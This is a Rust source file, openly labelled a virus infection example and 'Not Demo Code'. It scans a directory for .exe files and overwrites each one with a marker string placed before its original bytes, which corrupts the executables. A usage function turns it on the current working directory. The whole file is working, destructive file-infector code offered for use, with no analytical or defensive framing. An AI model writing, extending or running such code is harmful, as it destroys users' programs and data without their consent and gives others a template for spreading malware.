// Simple Virus Infection Example - Not Demo Code
// Basic example of file infection

use std::fs;
use std::path::Path;

pub struct SimpleInfection;

impl SimpleInfection {
    pub fn new() -> Self {
        Self
    }

    // Simple: Check if file can be infected
    pub fn can_infect(&self, path: &Path) -> bool {
        // Only infect .exe files
        if let Some(ext) = path.extension() {
            return ext == "exe";
        }
        false
    }

    // Simple: Basic file infection (append virus code)
    pub fn infect_file(&self, target_path: &Path) -> Result<(), Box<dyn std::error::Error>> {
        if !self.can_infect(target_path) {
            return Err("Cannot infect this file type".into());
        }

        // Read original file
        let mut original_data = fs::read(target_path)?;

        // Create simple virus signature
        let virus_marker = b"SIMPLE_VIRUS_INFECTED";

        // Check if already infected
        if original_data.windows(virus_marker.len()).any(|window| window == virus_marker) {
            return Err("File already infected".into());
        }

        // Create infected file: marker + original data
        let mut infected_data = Vec::new();
        infected_data.extend_from_slice(virus_marker);
        infected_data.extend_from_slice(&original_data);

        // Write back
        fs::write(target_path, infected_data)?;

        Ok(())
    }

    // Simple: Find files to infect
    pub fn find_targets(&self, directory: &Path) -> Vec<std::path::PathBuf> {
        let mut targets = Vec::new();

        if let Ok(entries) = fs::read_dir(directory) {
            for entry in entries.flatten() {
                let path = entry.path();
                if self.can_infect(&path) {
                    targets.push(path);
                }
            }
        }

        targets
    }

    // Simple: Spread to directory
    pub fn spread_to_directory(&self, directory: &Path) -> usize {
        let targets = self.find_targets(directory);
        let mut infected_count = 0;

        for target in targets {
            if self.infect_file(&target).is_ok() {
                infected_count += 1;
            }
        }

        infected_count
    }
}

// Simple usage example
pub fn simple_infection_example() {
    let infection = SimpleInfection::new();

    // Example: Infect files in current directory
    if let Ok(current_dir) = std::env::current_dir() {
        let infected = infection.spread_to_directory(&current_dir);
        println!("Infected {} files", infected);
    }
}